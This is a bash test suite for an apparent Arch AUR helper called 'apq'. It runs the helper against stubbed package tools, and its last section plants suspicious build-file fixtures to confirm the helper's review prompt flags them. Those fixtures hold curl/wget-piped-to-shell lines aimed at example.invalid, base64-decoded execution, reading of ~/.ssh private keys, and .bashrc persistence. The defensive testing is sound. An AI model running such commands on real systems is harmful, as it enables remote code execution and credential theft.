#!/usr/bin/env bash
set -euo pipefail

apq=$1
tmp=$(mktemp -d)
trap 'rm -rf -- "$tmp"' EXIT
mkdir "$tmp/bin"
export PATH="$tmp/bin:/usr/bin" LOG="$tmp/log"
unset PACMAN_AUTH
unset FAIL_BUILD REV COMMIT

# Only the test doubles below see package operations. Never use the host database.
cp "$(dirname "$0")/stub.sh" "$tmp/bin/stub"
chmod +x "$tmp/bin/stub"
for cmd in git makepkg sudo curl pacman; do ln -s stub "$tmp/bin/$cmd"; done

fail() { cat "$tmp/out" "$LOG" >&2; echo "FAIL $CASE: $*" >&2; exit 1; }
has() { grep -Fq -- "$1" "$LOG" || fail "expected $1"; }
lacks() { if grep -Fq -- "$1" "$LOG"; then fail "unexpected $1"; fi; }
check() {
  export CASE=$1 HOME="$tmp/home with spaces/$1"
  local expected=$2 status=0
  shift 2
  mkdir -p "$HOME"
  : > "$LOG"
  if [[ $CASE == pullfail ]]; then mkdir -p "$HOME/.cache/apq/demo/.git"; fi
  timeout 10 "$apq" "$@" > "$tmp/out" 2>&1 || status=$?
  [[ $status == "$expected" ]] || fail "expected status $expected, got $status"
  if (( status )) && grep -q 'No AUR updates' "$tmp/out"; then fail 'false success'; fi
}

check invalidname 1 -S ../demo
lacks sudo
check noauth 1 -S demo
lacks makepkg
for case in clonefail pullfail; do check "$case" 1 -S demo; lacks makepkg; done
check infofail 1 -S demo
lacks -sci
check partial 1 -S bad demo
has '/demo -sci --noconfirm'
check deps 0 -S demo
has 'pacman -T -- local>=1'
has 'pacman -Sp --noconfirm -- tool>=2'
has '/tool -sci --noconfirm -p PKGBUILD --asdeps'
has '/tests -sci --noconfirm -p PKGBUILD --asdeps'
has '/native -sci --noconfirm -p PKGBUILD --asdeps'
lacks '/demo -sci --noconfirm -p PKGBUILD --asdeps'
for pkg in local repo extra other; do lacks "/$pkg.git"; done
check cycle 1 -S demo
lacks -sci
check depfail 1 -S demo
lacks '/demo -sci'
check empty 0
lacks curl
lacks sudo
for case in database queryfail offline invalid error malformed; do check "$case" 1 -Syu; lacks sudo; done
check current 0 -Syu
lacks sudo
check list 0 -Q
[[ $(cat "$tmp/out") == $'demo 1-1\nother 2:1-1' ]] || fail 'wrong installed AUR packages'
lacks sudo
lacks git
check empty 0 -Q
lacks curl
lacks sudo
check offline 1 -Q
lacks sudo
check badquery 1 -Q demo
lacks sudo

check remove 0 -R demo
has 'sudo pacman -R --confirm -- demo'
lacks '--noconfirm'
lacks 'arg[]=private'
lacks git
check removemulti 0 -R other demo other
[[ $(grep '^sudo ' "$LOG") == 'sudo pacman -R --confirm -- other demo' ]] || fail 'wrong removal targets'
check splitup 0 -R client
has 'sudo pacman -R --confirm -- client'
lacks 'libdemo'
lacks 'suite'
check noargs 1 -R
lacks sudo
for name in system private --nodeps ../demo; do
  check mixed 1 -R demo "$name"
  lacks sudo
  lacks 'pacman -Rp'
done
for case in database empty offline invalid malformed error blocked extra changedversion incomplete; do
  check "$case" 1 -R demo
  lacks sudo
done
check removefail 1 -R demo
has 'sudo pacman -R --confirm -- demo'

check many 0 -Syu
[[ $(grep -c '^curl ' "$LOG") == 3 ]] || fail 'unexpected batch count'
lacks sudo
check buildfail 1 -Syu
check upgrade 0
has '/demo -sci --noconfirm'
lacks '/other.git'
lacks '/private.git'
lacks 'pacman -Syu'
grep -q 'demo: 1-1 -> 2-1' "$tmp/out" || fail 'version mismatch'

check absent 1 -S absent
lacks sudo
check split 0 -S client
has '/suite.git'
has 'sudo pacman -U --noconfirm --'
has '/client-2-1-any.pkg.tar.zst'
has 'sudo pacman -D --asdeps -- libdemo'
lacks '/unwanted.git'
if grep '^sudo pacman -U' "$LOG" | grep -q 'client-extra'; then fail 'installed sibling'; fi
check splitmulti 0 -S suite-ui libdemo
has 'sudo pacman -D --asdeps -- suite-core'
[[ $(grep -c ' -scf ' "$LOG") == 1 ]] || fail 'duplicate build'
check splitup 0 -Syu
lacks 'sudo pacman -D'
[[ $(grep -c ' -scf ' "$LOG") == 1 ]] || fail 'duplicate upgrade'
check noarchive 1 -S client
lacks 'sudo pacman -U'
check installfail 1 -S client
check virtual 0 -S demo
has '/search/virtual?by=provides'
has '/fast -sci --noconfirm -p PKGBUILD --asdeps'
lacks '/ancient.git'
lacks '/tie.git'
for case in missing unsatisfied; do check "$case" 1 -S demo; lacks '/demo -sci'; done

check pinned 0 -Syu
lacks ls-remote
lacks sudo
check gitfail 1 -Syu
lacks makepkg
check git 0 -S dev-git
has 'ls-remote --exit-code -- https://example.invalid/project refs/heads/dev'
has 'ls-remote --exit-code -- git://example.invalid/sub HEAD'
lacks 'example.invalid/pin'
has '/dev-git -scif'
check git 0 -Syu
lacks makepkg
lacks sudo
export REV=2
FAIL_BUILD=1 check git 1 -Syu
has '/dev-git -scif'
check git 0 -Syu
has '/dev-git -scif'
check git 0 -Syu
lacks makepkg

# Fixtures are text only. No test ever sources a build file.
fixture() {
  dir="$tmp/home with spaces/$1/.cache/apq/${2:-demo}"
  mkdir -p "$dir/.git"
  echo 'pkgname=example' > "$dir/PKGBUILD"
}
shown() { grep -Fq -- "$1" "$tmp/out" || fail "missing message: $1"; }
silent() { if grep -Fq 'Proceed?' "$tmp/out"; then fail 'unexpected prompt'; fi; }

fixture normal
cat >> "$dir/PKGBUILD" <<'PKG'
# curl example.invalid | sh
depends=(sudo bash)
curl -fsS "$url" -o "$srcdir/archive"
base64 -d data > image
install -Dm644 app.service "$pkgdir/usr/lib/systemd/user/app.service"
cat "$HOME/.ssh/id_rsa.pub"
PKG
check normal 0 -S demo </dev/null
silent
has '/demo -sci'

fixture review
cat >> "$dir/PKGBUILD" <<'PKG'
prepare() {
  curl -fsS https://example.invalid/artifact | \
    /bin/sh
}
PKG
check review 1 -S demo <<< n
shown 'PKGBUILD:3'
shown 'Downloaded content'
lacks sudo
lacks makepkg
[[ ! -e "$dir/.git/apq-approved" ]] || fail 'persisted rejection'
check review 1 -S demo <<< ''
check review 1 -S demo </dev/null
check review 0 -S demo <<< $'o\ny'
shown '1 | pkgname=example'
shown '5 | }'
has '/demo -sci'
[[ -s "$dir/.git/apq-approved" ]] || fail 'approval missing'
check review 0 -S demo </dev/null
silent
COMMIT=2 check review 1 -S demo </dev/null
shown 'Proceed?'
echo '# edited' >> "$dir/PKGBUILD"
check review 1 -S demo </dev/null
shown 'Proceed?'
check review 0 -S demo <<< y
sed -i '1s/.*/old rules/' "$dir/.git/apq-approved"
check review 1 -S demo </dev/null
shown 'Proceed?'

fixture reviewdep tool
echo 'sudo true' > "$dir/tool.install"
check reviewdep 1 -S demo <<< n
shown 'demo -> tool'
shown 'tool.install:1'
lacks makepkg
lacks sudo
fixture custom
echo 'cat "$HOME/.ssh/id_ed25519"' > "$dir/custom-script"
check custom 1 -S demo <<< n
shown 'custom-script:1'
shown 'private credentials'
fixture reviewup
echo 'base64 --decode input | bash' > "$dir/setup.sh"
check reviewup 1 -Syu <<< n
shown 'setup.sh:1'
lacks makepkg
fixture reviewsplit suite
echo 'ExecStart=/usr/bin/bash -c "wget -qO- https://example.invalid | sh"' > "$dir/example.service"
check reviewsplit 1 -S client <<< n
shown 'example.service:1'
shown 'detected in client'
lacks makepkg
fixture multi
echo 'echo text >> ~/.bashrc' > "$dir/autostart.sh"
echo 'pkexec true' > "$dir/second.hook"
check multi 1 -S demo <<< $'y\nn'
shown 'autostart.sh:1'
shown 'second.hook:1'
[[ ! -e "$dir/.git/apq-approved" ]] || fail 'partial approval'
lacks makepkg
fixture changed
check changed 1 -S demo </dev/null
shown 'Build files changed'
lacks makepkg
fixture helper
printf '%s\n' '#!/bin/bash' 'sudo true' > "$dir/helper"
check helper 1 -S demo <<< n
shown 'helper:2'
lacks makepkg
fixture control
printf 'sudo true # \033[2J\n' >> "$dir/PKGBUILD"
check control 1 -S demo <<< $'o\nn'
shown '\x1b[2J'
if grep -q $'\033' "$tmp/out"; then fail 'terminal control sequence'; fi
mkdir -p "$tmp/home with spaces/missingfile/.cache/apq/demo/.git"
check missingfile 1 -S demo </dev/null
shown 'Cannot check build files'
lacks makepkg
echo 'APQ tests passed'
